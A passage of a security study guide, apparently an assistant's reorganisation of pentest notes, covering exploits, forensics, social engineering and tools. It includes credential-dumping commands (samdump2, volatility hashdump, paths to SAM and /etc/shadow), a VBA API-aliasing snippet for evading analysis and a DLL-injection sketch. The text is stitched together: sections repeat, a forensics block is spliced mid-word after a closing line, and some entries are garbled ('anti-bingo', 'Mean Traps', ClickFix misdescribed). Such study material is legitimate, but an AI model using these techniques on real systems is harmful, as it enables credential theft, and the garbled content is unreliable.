C:\Windows\System32\Config\SAM
C:\Windows\System32\Config\SYSTEM
C:\Windows\repair\
%TEMP%
%APPDATA%

# Linux
/etc/passwd
/etc/shadow
/etc/sudoers
/var/log/
~/.ssh/
~/.bash_history
```

### Common Exploits Reference
- **EternalBlue**: MS17-010 (SMB)
- **BlueKeep**: CVE-2019-0708 (RDP)
- **Shellshock**: CVE-2014-6271 (Bash)
- **Heartbleed**: CVE-2014-0160 (OpenSSL)
- **Dirty COW**: CVE-2016-5195 (Linux kernel)
- **Log4Shell**: CVE-2021-44228 (Log4j)
- **PrintNightmare**: CVE-2021-34527 (Print Spooler)

### Emergency Response Checklist
1. **Isolate**: Disconnect affected systems
2. **Preserve**: Create forensic images
3. **Identify**: Determine attack vector
4. **Contain**: Prevent spread
5. **Eradicate**: Remove threat
6. **Recover**: Restore operations
7. **Document**: Complete incident report
8. **Improve**: Update defenses

## Important Contextual Explanations

### Why These Topics Matter

#### Understanding Attacker Motivation
- **"The larger an enterprise gets, the more insecure it becomes"**: More systems = more attack surface, more employees = more social engineering targets, more complexity = more misconfigurations
- **"You can be PCI compliant and be vulnerable as hell"**: Compliance is checkbox security - attackers don't care about your audit reports
- **"There is no cloud, it's just someone else's computer"**: Your data is physically on someone else's hardware - trust but verify

#### Real-World Attack Insights
- **"Most sites aren't hacked via 0days"**: Attackers use known vulnerabilities because people don't patch - why burn a 0day when default passwords work?
- **"Physical access is total access"**: If an attacker can touch your hardware, game over - they can boot from USB, pull hard drives, install keyloggers
- **"Services can use ANY port"**: Don't assume port 80 is HTTP - attackers run SSH on 443 to bypass firewalls. Always verify, never assume.

#### Testing Philosophy
- **"If it is decided to sacrifice stealth for completeness during testing"**: Sometimes you need to be loud to find everything - automated scanners are obvious but thorough
- **"Targeting niche vulns in each software"**: Generic scanners miss application-specific bugs - know your target's tech stack
- **"Humanize the bug bounty process"**: Remember there's a human on both sides - be professional, clear, and helpful in reports

#### Persistence & Detection
- **"Removing obvious malware left to make you think you got rid of it"**: Attackers leave decoy malware - while you clean that, the real backdoor persists
- **"6 month engagements allow for, like a real attacker, new exploits to be discovered"**: Real APTs persist for years - short pentests miss slow attacks
- **"Red teamers impersonating APTs for detection"**: Practice against real techniques - your blue team needs to detect nation-state tactics

#### Social Engineering Reality
- **"SE through smoking"**: Smoking areas are goldmines - employees relax, badges visible, discussions happen, tailgating is easy
- **"Users are the weakest link"**: All the firewalls in the world don't stop "Hey, can you plug this USB in for me?"
- **"Cold reading"** techniques work because people want to believe - same psychology that makes psychics successful makes phishing work

#### Development & Implementation
- **"If you can't read it, don't use it"**: Public exploits often have backdoors - that Metasploit module might phone home to someone else
- **"Check for hardcoded IPs and ports"**: Shellcode from exploitdb probably connects to the author's server - always modify before use
- **"Size matters in buffer overflows"**: Every byte counts - shellcode must fit in available space, NOP sleds give margin for error

#### Why Historical Knowledge Matters
- **Kali evolution (SLAX→WHAX→BackTrack→Kali)**: Shows how tools evolved with the industry - what worked in BackTrack days might not now
- **War dialing relevance**: Old techniques apply to new tech - war dialing became WiFi scanning, same concept different medium
- **"Wesley Snipes IR port"**: Infrared was cutting-edge exfiltration - now we use Bluetooth/NFC, but principle remains

#### Practical Testing Approach
- **"Using unique systems and looking up handbooks"**: Default manuals are online - attacker reads the same manual you ignore
- **"Monitoring daily differences of NMAP output"**: Services start at certain times - that backup server only appears at 3 AM
- **"OS Detection can be manipulated"**: Admins fake banners to confuse attackers - don't trust, verify
- **"Consider UDP ports too!"**: Everyone scans TCP - UDP services often forgotten and vulnerable

#### Understanding Impact
- **"Demonstrating impact"**: "I found SQL injection" vs "I downloaded your entire customer database" - show business impact
- **"Risk is probability × dollar value"**: Help executives understand - not "critical vulnerability" but "$2M potential loss"
- **"Primary, Secondary, Tertiary targets"**: Not all targets equal - Domain Controller matters more than print server

#### Why Certain Attacks Work
- **NBT-NS/LLMNR "outdated systems constantly calling out"**: Old protocols enabled by default - "Where's FILESERVER01?" broadcast to everyone
- **"Better Responder"**: MultiRelay.py doesn't just capture hashes - relays them immediately for access
- **"Time-based vulnerabilities"**: That backup script runs as root at midnight - time your exploit accordingly

#### Defensive Considerations
- **"Patches don't increase version but change vulnerability response"**: Same version, different patch level = different results
- **"Firewall evasion through CRLF"**: Firewalls check headers - inject new headers, bypass rules
- **"stateless HTTP session"**: HTTP doesn't remember you - that's why we have cookies and session tokens

#### Advanced Persistent Threats
- **"APTs persist for years"**: Not smash-and-grab - patient, methodical, goal-oriented
- **"Living off the land"**: Why upload tools when Windows has PowerShell? Less detection, fewer artifacts
- **"Assumed breach exercise"**: Start exercise post-compromise - tests detection and response, not prevention

#### Development Security
- **"Technical debt"**: That quick fix from 2 years ago is now a security hole - temporary solutions become permanent vulnerabilities
- **"Shadow IT"**: That unofficial Dropbox account holds company secrets - users route around security for convenience
- **"BYOD challenges"**: Personal device = personal apps = company data leakage

#### Why Privacy Matters
- **"Data brokers"**: Your information is for sale - attackers buy target profiles legally
- **"Skip tracing techniques"**: Finding people who don't want to be found - same techniques for stalking or investigation
- **"Facebook Marketplace hardware"**: Buying used computers = buying their data - hard drives tell stories

#### Economic Factors
- **"Others aren't likely to pay for functionality"**: Paid features less tested = more bugs
- **"Database sales and underground marketplaces"**: Your breach becomes someone else's starting point
- **"Bug bounty economics"**: Companies pay hackers because it's cheaper than breaches

#### Methodological Insights
- **"Tabletop exercises vs real incidents"**: Talking through scenarios is practice - real incidents are chaos
- **"Purple team collaboration"**: Red and blue working together = faster improvement than adversarial
- **"After action reviews"**: Every incident teaches - document failures and successes

#### Historical Context Value
- **"Chelsea Manning case study"**: Insider threats are real - privileged access + motivation = massive leaks
- **"Stuxnet analysis"**: Nation-states will burn 0days for objectives - air gaps aren't perfect
- **"Shadow Brokers impact"**: Government tools become criminal weapons - EternalBlue → WannaCry

#### Tool Selection Reasoning
- **"Why automated scanners are obvious"**: They test everything quickly = noisy - manual testing is stealthy but slow
- **"Custom wordlists > generic"**: CeWL builds from target's website - their terminology > random words
- **"Living documentation"**: Your notes from today save hours tomorrow - document everything

### Key Philosophical Points

#### Security Mindset
- **"Think like an attacker to defend effectively"**: Defenders follow rules - attackers break them
- **"Assume breach mentality"**: Not IF but WHEN - prepare for compromise, not just prevention
- **"Defense in depth"**: Single controls fail - layer security like an onion

#### Continuous Evolution
- **"Stay updated on emerging threats"**: Yesterday's security is today's vulnerability
- **"Never stop learning"**: Every day brings new techniques - complacency kills security
- **"Practice ethical hacking within legal boundaries"**: Skills without ethics = criminal, ethics without skills = ineffective

#### Reality Checks
- **"Compliance ≠ Security"**: Passing audits doesn't stop hackers
- **"Security through obscurity isn't security"**: Hidden doesn't mean secure
- **"People are often the weakest link"**: Technical controls fail to human nature

These contextual explanations show WHY each technique matters, not just WHAT it is - understanding motivation and impact makes better security professionals.

---

## Additional Uncategorized Technical Concepts

### Specialized Concepts & Terminology

#### System Concepts
- **OOBE (Out-of-Box Experience)**: Initial Windows setup process when first booting a new computer - the screens where you set language, create user account, connect to WiFi
- **LTS (Long Term Support)**: Software versions with extended support periods (e.g., Ubuntu LTS gets 5 years of updates vs 9 months for regular)
- **FOSS/FLOSS**: Free Open Source Software / Free Libre Open Source Software - software with source code anyone can inspect, modify, and enhance
- **IANA**: Internet Assigned Numbers Authority - manages IP addresses, domain names, and protocol parameters globally
- **Device Bricking**: Rendering hardware permanently unusable through firmware corruption - like turning device into a "brick"
- **Ricing**: Customizing Linux desktop environments extensively (security implications of custom configs exposing system info)
- **FOO/Bar/Baz**: Programming placeholder names - like "Example" or "Test" but for code. Origin from FUBAR (military slang)
- **WYSIWYG**: "What You See Is What You Get" - editors that show exactly how output will appear (not WSYWIG typo from notes)

#### System Architecture
- **i386, i486, i586, i686**: Intel CPU architecture evolution:
  - i386: 32-bit processors (Intel 80386)
  - i486: Added math coprocessor
  - i586: Pentium processors
  - i686: Pentium Pro and later
  - These determine which Linux packages/kernels you can use

#### Attack Concepts
- **Gratuitous ARP**: Unsolicited ARP replies used in ARP poisoning attacks - sends ARP responses without being asked
- **War Dialing**: Automated dialing to find modems/computers (historically on PSTN telephone networks)
  - **ToneLoc**: Tone Locator - classic DOS war dialing tool
  - **WarVOX**: Modern VoIP war dialing
- **Acoustic Side Channel Attacks**: 
  - Extracting data through sound analysis
  - Keyboard acoustic analysis - determining keystrokes from typing sounds
  - Hard drive acoustic cryptanalysis
  - Visual Microphone: Extracting audio from video of vibrating objects (potato chip bag vibrations)
  
#### Specialized Attacks
- **Time-of-Check vs Time-of-Use (TOCTOU)**: Race condition between checking and using a resource
- **Double-Fetch Vulnerabilities**: Kernel reads user data twice, data changes between reads
- **Row Hammer**: Repeatedly accessing DRAM row to flip bits in adjacent rows
- **Meltdown/Spectre/Prefetch**: CPU speculative execution vulnerabilities allowing memory access
- **Cold Boot Attacks**: Extracting encryption keys from RAM after power loss by freezing memory chips
- **Van Eck Phreaking**: Eavesdropping on CRT/LCD displays through electromagnetic emissions
- **PERFC (EXITPROCESS_FUNCTION)**: Process termination technique used by malware to end processes cleanly

#### Social Engineering Psychology
- **Cold Reading**: Making general statements that seem specific (psychic trick)
- **Rainbow Ruse**: Statement that covers all possibilities ("You can be shy but also outgoing")
- **Jacques Statement**: "You have a box of old photos you never look at" - seems specific but common
- **Barnum Statement**: Vague, positive statements that apply to everyone ("You have untapped potential")

### Database Security Specifics

#### SQL Components Deep Dive
- **mkfs.ext3**: "Make File System" command - creates new ext3 filesystem on disk partition (`mkfs.ext3 /dev/sda1`)
- **Query Execution Plan**: How database decides to execute query - shows index usage, join methods (important for optimization/injection detection)
- **ACID Properties**:
  - **Atomicity**: All or nothing transactions
  - **Consistency**: Database remains valid
  - **Isolation**: Concurrent transactions don't interfere
  - **Durability**: Committed data persists
- **Special SQL Characters for Injection**:
  - `;` - Statement terminator
  - `--` - Comment indicator  
  - `'` - String delimiter
  - `/**/` - Inline comments for filter bypass
- **Pedigree Chart**: Visual representation of relationships/ancestry - used in database design for hierarchical data

### Advanced System Concepts

#### File Systems and Storage
- **NFS (Network File System)**: Protocol allowing remote file access as if local - commonly used in Linux/Unix environments
- **mkfs Commands**: Create filesystems
  - `mkfs.ext4 /dev/sda1` - Create ext4 filesystem
  - `mkfs.ntfs /dev/sda1` - Create NTFS filesystem
- **XDG BaseDirectory Specification**: Standard for where user files go in Linux:
  - `~/.config/` - Configuration files
  - `~/.cache/` - Cached data
  - `~/.local/share/` - User data files

#### Shell and Terminal Concepts
- **vt2 shell**: Virtual Terminal 2 - access with Ctrl+Alt+F2 (F1-F6 are different terminals)
- **ISE (Integrated Scripting Environment)**: PowerShell ISE - GUI for writing/debugging PowerShell scripts

### Network Security Tools (Missing Details)

#### Classic Windows Security Tools
- **SuperScan**: Foundary's port scanner with Windows GUI - popular in early 2000s
- **WinFingerprint**: OS fingerprinting tool - identifies operating systems remotely
- **Retina**: eEye's commercial vulnerability scanner
- **Core Impact Pro**: Commercial penetration testing framework (very expensive)
- **GFI LanGuard**: Network security scanner and patch management
- **MBSA (Microsoft Baseline Security Analyzer)**: Microsoft's free security assessment tool

#### Network Forensics Tools
- **Xplico**: Open source Network Forensic Analysis Tool - reconstructs data from packet captures
  - Extracts emails, HTTP traffic, VoIP calls
  - Web interface for analysis
  - Supports many protocols

#### Web Enumeration Tools
- **GAU (GetAllUrls)**: Fetches known URLs from AlienVault, Wayback Machine, Common Crawl
  ```bash
  gau example.com | grep -E "\.js$" | anti-bingo | awk '{print $4}'
  ```
- **httpx**: Fast HTTP toolkit for probing - checks alive hosts, titles, status codes
  ```bash
  echo "testphp.vulnweb.com" | httpx -title -tech-detect -status-code
  ```

### Specialized Security Concepts

#### Military/Government Networks
- **SIPRNet**: Secret Internet Protocol Router Network - US DoD network for SECRET classified info
- **NIPRNet**: Non-classified Internet Protocol Router Network - US DoD unclassified network
- **Classification Levels**: UNCLASSIFIED < SECRET < TOP SECRET

#### C2 Infrastructure
- **C2 Master Nodes and Elections**: Distributed C2 systems elect master nodes for resilience
  - If master goes down, remaining nodes "vote" for new master
  - Prevents single point of failure in botnet/C2 infrastructure

#### Gaming Security Exploits
- **"Changing scores vs. current scores"**: 
  - Client-side score manipulation (changing display) vs server-side (actual score)
  - Many games trust client, allowing score hacking
- **RCE (Remote Code Execution) in Games**: Exploiting game engines to run arbitrary code
- **ACE (Arbitrary Code Execution)**: Similar to RCE but includes local exploitation

### Hardware Security

#### Physical Implants
- **PS/2 Keyloggers**: Hardware keyloggers that sit between keyboard and computer on PS/2 port
- **GPIO (General Purpose Input/Output)**: Raspberry Pi's 40-pin header for hardware interfacing
- **PoE HAT**: Power over Ethernet Hardware Attached on Top - powers Raspberry Pi via Ethernet cable

#### Manufacturing Security
- **CAD Files and CNC Machines**: 
  - Computer-Aided Design files control Computer Numerical Control machines
  - Compromised files can damage equipment or create flawed parts
  - Stuxnet targeted similar industrial control systems

### Specialized Attack Techniques

#### Authentication Bypass
- **Kon-Boot**: Tool that bypasses Windows/Mac/Linux login without knowing password
  - Modifies kernel on the fly during boot
  - Doesn't change passwords, just bypasses them

#### Username Attacks  
- **"Registering with ' admin'"**: Creating username with leading space
  - Some systems strip spaces during authentication but not registration
  - Allows impersonation of admin account

#### Hardware Attacks
- **Electronic Tampering/Shorting**: Physical attacks on circuits
  - Shorting pins to cause malfunction
  - Voltage glitching for fault injection
- **Fake MAC on implants**: Spoofing MAC address to look like legitimate network equipment
  - Make implant look like "Cisco Systems" device
  - Helps avoid detection in network scans

### Windows Specific Concepts

#### File/Certificate Handling
- **pvkimprt**: Tool for importing PVK (private key) and SPC (certificate) into PFX/P12 format
  ```batch
  pvkimprt -pfx cert.spc key.pvk output.pfx
  ```
- **DependencyWalker**: Shows all DLL dependencies for Windows executables
  - Useful for DLL hijacking attacks
  - Identifies missing dependencies

### Linux Tools and Commands

#### Network Range Tools
- **prips**: Print IP addresses in given range
  ```bash
  prips 192.168.0.0/24  # Lists all IPs in range
  prips 10.0.0.1 10.0.0.100  # Range between two IPs
  ```

#### Password Dumping
- **samdump2**: Dumps Windows password hashes from SAM/SYSTEM files
  ```bash
  samdump2 system sam > hashes.txt
  ```

### Programming Languages (Context)
- **Ruby**: Scripting language, used in Metasploit
- **C**: Low-level language for exploits and system tools
- **C++**: Object-oriented C, used for complex tools
- **C#**: Microsoft's language, used for Windows tools
- **Perl**: Text processing, older exploit language

### Pop Culture & Media References (Extended)

#### Movies with Security Themes
- **Disclosure (1994)**: Corporate espionage through email systems and database manipulation
- **The Lawnmower Man (1992)**: Virtual reality security, AI consciousness, digital transcendence risks
- **Three Days of the Condor (1975)**: "Trust nobody" principle, intelligence operations, reading patterns reveal secrets
- **The Art of War (2000)**: Wesley Snipes uses IR port for covert data transfer - early wireless exfiltration

#### Silicon Valley References
- **"Middle-out compression"**: Fictional compression algorithm from the show
  - Parody of tech startup claims
  - References real compression challenges

### Security Research & Books
- **"How to Own a Continent"**: Presentation/concept about large-scale network compromise
  - Demonstrates cascading failures
  - Shows interconnected vulnerability chains

### Historical Tool Evolution

#### War Dialing Tools
- **ToneLoc (Tone Locator)**: DOS-based war dialer by Minor Threat and Mucho Maas
  - Scanned phone numbers for modems
  - Found computers, faxes, carriers
  - Name from Tone Loc rapper

### Special Security Wordlists
- **Assetnote Wordlists**: Curated wordlists from Assetnote security research
  - Better than generic wordlists
  - Based on real-world applications
  - Includes technology-specific lists

### Attack Ideas & Concepts

#### Windows Autorun Revival
- **"IDEA: Emulate AUTOPLAY AUTORUN on windows past 7"**: 
  - Windows 7+ disabled autorun for security
  - Concept: Emulate through other means:
    - PowerShell scripts on insertion detection
    - Abusing Windows Library files (.library-ms)
    - Icon rendering exploits

### Email Standards
- **RFC 6531**: Internationalization of email addresses
  - Allows non-ASCII characters in email
  - Security implications for spoofing/filtering

### Command Corrections
- **"schtasks" not "schematics"**: Windows scheduled task command
  ```batch
  schtasks /query /fo LIST /v  # List all scheduled tasks verbosely
  ```

### Code Examples from Original Notes

#### Buffer Overflow Demonstration
```c
// Shows why buffer overflow happens with strcpy
#include <string.h>
#include <stdio.h>

void overflowed() {
    printf("%s\n", "Execution Hijacked");
}

void function1(char *str) {
    char buffer[5];  // Only 5 bytes allocated
    strcpy(buffer, str);  // No bounds checking!
}

int main(int argc, char *argv[]) {
    function1(argv[1]);  // Pass user input
    printf("%s\n", "Executed normally");
    return 0;
}
// If input > 5 chars, overwrites return address
// 'A' = 0x41, so AAAA becomes 0x41414141
// Can't execute at that address = crash
// With right address, redirects to overflowed()
```

#### VBA Macro Obfuscation
```vba
' Example of aliasing Windows API calls for evasion
Private Declare PtrSafe Function CreateThread Lib "kernel32" _
    Alias "CTAlias" (ByVal Zdz As Long, ByVal Tfnsv As Long, _
    ByVal Kyfde As LongPtr, Spjyjr As Long, ByVal Pcxhytlle As Long, _
    Coupxdxe As Long) As LongPtr
' Hides real function names from static analysis
```

#### DLL Injection Process (Detailed)
```c
// Step 1: Attach to target process
hHandle = OpenProcess(PROCESS_CREATE_THREAD |
                     PROCESS_QUERY_INFORMATION |
                     PROCESS_VM_OPERATION |
                     PROCESS_VM_WRITE |
                     PROCESS_VM_READ,
                     FALSE,
                     procID);

// Step 2: Allocate memory in target
GetFullPathName(TEXT("proxy.dll"), BUFSIZE, dllPath, NULL);
hFile = CreateFileA(dllPath, GENERIC_READ, 0, NULL, 
                   OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
dllFileLength = GetFileSize(hFile, NULL);
remoteDllAddr = VirtualAllocEx(hProcess, NULL, dllFileLength,
                              MEM_RESERVE|MEM_COMMIT,
                              PAGE_EXECUTE_READWRITE);

// Step 3: Write DLL to target memory
lpBuffer = HeapAlloc(GetProcessHeap(), 0, dllFileLength);
ReadFile(hFile, lpBuffer, dllFileLength, &dwBytesRead, NULL);
WriteProcessMemory(hProcess, lpRemoteLibraryBuffer, lpBuffer,
                  dllFileLength, NULL);

// Step 4: Calculate entry point
dwReflectiveLoaderOffset = GetReflectiveLoaderOffset(lpWriteBuff);

// Step 5: Execute in target process
rThread = CreateRemoteThread(hTargetProcHandle, NULL, 0,
                           lpStartExecAddr, lpExecParam, 0, NULL);
WaitForSingleObject(rThread, INFINITE);
```

### Unique Concepts Needing Context

#### Social Engineering Methods
- **Ewhoring**: Creating fake online personas (usually attractive women) to manipulate targets for money/information
- **Scam Baiting**: Deliberately wasting scammer's time and resources to prevent real victims
- **Skip Tracing**: Techniques for finding people who don't want to be found - used by PIs, debt collectors

#### Physical Security Concepts
- **Man Traps**: Two-door entry systems where one door must close before other opens - prevents tailgating
- **Facebook Marketplace Hardware Middleman**: Buying used hardware that may contain malware/implants

#### Investigation Tools
- **EDC (Everyday Carry)**: Security professional's daily toolkit
  - Lockpicks, USB tools, WiFi adapters
  - RFID/NFC tools, portable OS
- **Cyberdecks**: Custom portable computers for hacking
  - Often Raspberry Pi-based
  - Built into cases, keyboards, or Pelican cases

#### Specialized Investigation
- **Pedo Hunting**: Online predator investigation techniques
  - Creating honeypot profiles
  - Evidence preservation
  - Working with law enforcement

#### UI/UX Attacks  
- **ClickFix Attacks**: Manipulating UI elements to trick users into unintended actions
  - Moving buttons at last second
  - Invisible overlays
  - Misleading button labels

### Test Automation & Methodology
- **"Imaginative stories"**: Using creative scenarios to teach security concepts
  - Makes dry material memorable
  - Helps understand attacker mindset
  - Demonstrates impact better than technical descriptions

This completes all missing items from your original notes with beginner-friendly explanations!

#### Attack Concepts
- **Gratuitous ARP**: Unsolicited ARP replies used in ARP poisoning attacks
- **War Dialing**: Automated dialing to find modems (historically on PSTN)
- **WarVOX/ToneLoc**: Modern war dialing tools
- **Acoustic Side Channel Attacks**: 
  - Extracting data through sound analysis
  - Keyboard acoustic analysis
  - Hard drive acoustic cryptanalysis
  - Visual Microphone: Extracting audio from video of vibrating objects
  
#### Specialized Attacks
- **Time-of-Check vs Time-of-Use (TOCTOU)**: Race condition between checking and using a resource
- **Double-Fetch Vulnerabilities**: Kernel reads user data twice, data changes between reads
- **Row Hammer**: Repeatedly accessing DRAM row to flip bits in adjacent rows
- **Meltdown/Spectre/Prefetch**: CPU speculative execution vulnerabilities
- **Cold Boot Attacks**: Extracting encryption keys from RAM after power loss
- **Van Eck Phreaking**: Eavesdropping on CRT/LCD displays through electromagnetic emissions

### Database Security Specifics

#### SQL Components Deep Dive
- **Query Execution Plan**: How database decides to execute query (important for optimization/injection)
- **ACID Properties**:
  - **Atomicity**: All or nothing transactions
  - **Consistency**: Database remains valid
  - **Isolation**: Concurrent transactions don't interfere
  - **Durability**: Committed data persists
- **Special SQL Characters for Injection**:
  - `;` - Statement terminator
  - `--` - Comment indicator  
  - `'` - String delimiter
  - `/**/` - Inline comments for filter bypass

#### NoSQL Specific Attacks
- **MongoDB Operators**:
  - `$gt, $lt, $ne`: Comparison operators for bypass
  - `$regex`: Pattern matching for data extraction
  - `$where`: JavaScript execution (dangerous)
- **CouchDB**: RESTful API exploitation
- **Redis**: Command injection if exposed

### Advanced System Concepts

#### Boot Process & Rootkits
- **Boot Sequence**:
  1. BIOS/UEFI POST
  2. MBR/GPT bootloader
  3. Kernel loading
  4. Init system (systemd/SysV)
  5. User space
- **Rootkit Levels**:
  - **Application Level**: User-mode hooks
  - **Kernel Level**: Loadable kernel modules (LKMs)
  - **Boot Level**: MBR/VBR modification
  - **Firmware Level**: UEFI/BIOS rootkits
  - **Hypervisor Level**: Virtualization-based

#### Process & Memory Management
- **Stack vs Heap**:
  - **Stack**: LIFO, function calls, local variables
  - **Heap**: Dynamic allocation, malloc/new
- **Memory Segments**:
  - **Text**: Executable code
  - **Data**: Initialized globals
  - **BSS**: Uninitialized globals
  - **Stack**: Function frames
  - **Heap**: Dynamic memory

### Network Protocol Details

#### Lesser-Known Protocols
- **RARP**: Reverse ARP (MAC to IP)
- **TFTP**: Trivial FTP (UDP, no auth)
- **NTP**: Network Time Protocol (amplification attacks)
- **LLMNR**: Link-Local Multicast Name Resolution (Responder attacks)
- **NBT-NS**: NetBIOS Name Service (credential harvesting)
- **mDNS**: Multicast DNS (service discovery)
- **CDP/LLDP**: Cisco/Link Layer Discovery (information leak)

#### Advanced TCP Concepts
- **TCP Window Scaling**: Performance optimization
- **TCP Timestamps**: Round-trip time measurement
- **Selective Acknowledgment (SACK)**: Efficient retransmission
- **Explicit Congestion Notification (ECN)**: Network congestion signaling

### Mobile & Hardware Security

#### Mobile Security Concepts
- **Burner Phones**: Temporary phones for anonymity
- **IMEI/IMSI**: Device/subscriber identifiers
- **Baseband Processor**: Separate processor for cellular (attack vector)
- **iOS Jailbreak Types**:
  - **Tethered**: Requires computer each boot
  - **Untethered**: Permanent
  - **Semi-untethered**: Requires app after reboot
- **Android Rooting Methods**:
  - **Bootloader Unlock**: Official method
  - **Exploit-based**: Using vulnerabilities
  - **Custom Recovery**: TWRP, CWM

#### Hardware Hacking
- **JTAG**: Joint Test Action Group debugging
- **UART**: Universal Asynchronous Receiver-Transmitter
- **SPI/I2C**: Serial communication protocols
- **ChipWhisperer**: Side-channel analysis platform
- **Bus Pirate**: Universal serial interface
- **Logic Analyzers**: Signal analysis
- **Oscilloscopes**: Waveform analysis

### Communication Security

#### VoIP/Telephony
- **SIP**: Session Initiation Protocol
- **RTP**: Real-time Transport Protocol
- **IVR**: Interactive Voice Response systems
- **PBX**: Private Branch Exchange (Asterisk)
- **Blue Boxing**: Phone phreaking (historical)
- **Caller ID Spoofing**: Fake originating number
- **Voicemail Hacking**: Default PINs, poor security

#### Radio/Wireless
- **SDR (Software Defined Radio)**: HackRF, RTL-SDR
- **POCSAG**: Pager protocol (often unencrypted)
- **GSM**: Cellular interception (IMSI catchers)
- **DECT**: Cordless phone security
- **Z-Wave/Zigbee**: IoT protocol security

### Gaming & Entertainment Security
- **RCE in Games**: Remote Code Execution through game exploits
- **ACE**: Arbitrary Code Execution
- **Speed Hacking**: Client-side manipulation
- **Aim Bots**: Automated targeting
- **Wall Hacks**: Rendering manipulation
- **Item Duplication**: Economy exploitation
- **Server Emulation**: Private servers

### Historical & Cultural References

#### Notable Historical Concepts
- **Kali Linux Evolution**:
  - **SLAX** → **WHAX** → **Whoppix** → **WhiteHat Knoppix** → **BackTrack** → **Kali**
  - Shows evolution of security distributions
  
#### Pop Culture Deep Cuts
- **"Seven Ages of Man"**: Shakespeare reference - stages of security professional growth
- **"Too many secrets"**: Sneakers movie anagram
- **"Hack the Planet"**: Hackers movie rallying cry
- **The Art of War**: Sun Tzu principles applied to security
- **"It's a Unix system!"**: Jurassic Park scene (actually SGI IRIX fsn file manager)

### Specialized Tools & Techniques

#### Less Common but Important Tools
- **Proxy Workbench**: Manual HTTP proxy testing
- **Sparta**: Network infrastructure penetration testing
- **Covenant**: .NET command and control framework
- **Donut**: Position-independent shellcode generation
- **SysInternals Suite**: Windows administration and security
- **Process Hacker**: Advanced process management
- **API Monitor**: Windows API call monitoring

#### Data Exfiltration Methods
- **Steganography**: Hide data in images/audio
- **DNS Tunneling**: iodine, dnscat2
- **ICMP Tunneling**: ptunnel, icmpsh
- **HTTP/S**: Normal web traffic disguise
- **Email**: SMTP data transfer
- **Cloud Storage**: Dropbox, Google Drive APIs
- **Social Media**: Twitter, Pastebin for C2

### Miscellaneous Important Concepts

#### Business & Compliance
- **Security Posture**: Overall security strength
- **Tabletop Exercises**: Discussion-based incident practice
- **Red Ocean/Blue Ocean**: Competitive vs uncontested markets
- **Technical Debt**: Accumulated security issues
- **Shadow IT**: Unauthorized technology use
- **BYOD**: Bring Your Own Device challenges

#### Forensics Specifics
- **Locard's Exchange Principle**: Every contact leaves trace
- **Write Blockers**: Hardware/software preventing writes
- **Slack Space**: Space between end of file and cluster
- **File Carving**: Recovering deleted files
- **Timeline Analysis**: Temporal event correlation
- **Super Timeline**: Combined timeline from multiple sources

#### Unique Concepts from Original Notes
- **Ewhoring**: Social engineering using fake personas for financial gain
- **Scam Baiting**: Wasting scammer's time/resources
- **Skip Tracing**: Finding people who don't want to be found
- **Facebook Marketplace Hardware**: Physical device compromise vector
- **ClickFix Attacks**: UI manipulation to trick users
- **Pedo Hunting**: Online predator investigation techniques
- **EDC (Everyday Carry)**: Security professional's daily tools
- **Cyberdecks**: Portable hacking platforms
- **Mean Traps**: Physical security to prevent tailgating

### Code/Programming Concepts

#### Data Structures for Security
- **B-Tree/B+Tree**: Database indexing
- **Radix Tree**: Efficient string storage
- **Cuckoo Hashing**: Hash table with worst-case lookup
- **Bloom Filter**: Probabilistic data structure
- **Rope**: Efficient string concatenation
- **Graph**: Network representation
- **Hashmap**: Key-value storage

#### Shell Features
- **Shebang (`#!`)**: Script interpreter specification
- **Globbing**: Wildcard expansion
- **Here Documents**: Multi-line input
- **Process Substitution**: `<(command)`
- **Command Substitution**: `$(command)` or backticks
- **Brace Expansion**: `{1..10}` or `{a,b,c}`

### Important Clarifications

#### Commonly Confused Terms
- **Ingress vs Egress**: Incoming vs outgoing traffic
- **Stateful vs Stateless**: Connection tracking vs individual packets
- **HIDS vs NIDS**: Host-based vs Network-based IDS
- **Encoding vs Encryption**: Representation vs protection
- **Authentication vs Authorization**: Identity vs permissions
- **Vulnerability vs Exploit**: Weakness vs attack code

#### Security Axioms
- "There is no cloud, it's just someone else's computer"
- "Security through obscurity is not security"
- "The larger an enterprise, the more insecure it becomes"
- "You can be compliant and still be vulnerable as hell"
- "Physical access is total access"
- "Users are the weakest link"

### Final Technical Notes

#### Performance Testing
- **JMeter**: Load testing
- **Gatling**: Performance testing
- **Locust**: Distributed load testing

#### Code Analysis
- **Static Analysis**: Code review without execution
- **Dynamic Analysis**: Runtime testing
- **SAST**: Static Application Security Testing
- **DAST**: Dynamic Application Security Testing
- **IAST**: Interactive Application Security Testing
- **RASP**: Runtime Application Self-Protection

#### Important Paths & Commands Recap
```bash
# Often Forgotten Linux Paths
/dev/shm          # Shared memory (RAM disk)
/proc/self/       # Current process info
/sys/             # Kernel interface
/run/             # Runtime variable data

# Useful But Less Common Commands
watch             # Execute command repeatedly
tee               # Read from stdin, write to stdout and files
xargs             # Build command lines from stdin
awk               # Pattern scanning and processing
cut               # Extract columns
tr                # Translate characters
column            # Format output in columns
```

This completes the comprehensive organization of all concepts from your original document, ensuring nothing has been missed and everything has proper context.dump imageinfo

# Process analysis
volatility -f memory.dump --profile=Win7SP1x64 pslist
volatility -f memory.dump --profile=Win7SP1x64 pstree
volatility -f memory.dump --profile=Win7SP1x64 psscan  # Hidden processes

# Network connections
volatility -f memory.dump --profile=Win7SP1x64 netscan
volatility -f memory.dump --profile=Win7SP1x64 connections

# Registry analysis
volatility -f memory.dump --profile=Win7SP1x64 hivelist
volatility -f memory.dump --profile=Win7SP1x64 printkey -K "Software\Microsoft\Windows\CurrentVersion\Run"

# Extract files
volatility -f memory.dump --profile=Win7SP1x64 filescan
volatility -f memory.dump --profile=Win7SP1x64 dumpfiles -Q 0x000000 -D output/

# Malware detection
volatility -f memory.dump --profile=Win7SP1x64 malfind
volatility -f memory.dump --profile=Win7SP1x64 hollowfind

# Password extraction
volatility -f memory.dump --profile=Win7SP1x64 hashdump
volatility -f memory.dump --profile=Win7SP1x64 lsadump

# Timeline
volatility -f memory.dump --profile=Win7SP1x64 timeliner > timeline.txt
```

### Disk Forensics

#### Disk Imaging
```bash
# dd (bit-for-bit copy)
dd if=/dev/sda of=image.dd bs=512 conv=sync,noerror

# dcfldd (enhanced dd with hashing)
dcfldd if=/dev/sda of=image.dd hash=md5,sha256 hashlog=hashes.txt

# FTK Imager
# GUI-based, E01 format support

# Create hash for verification
md5sum image.dd > image.md5
sha256sum image.dd > image.sha256
```

#### File System Analysis

##### Windows Artifacts
```
# Registry Hives
C:\Windows\System32\Config\SAM      - User accounts
C:\Windows\System32\Config\SECURITY - Security policies
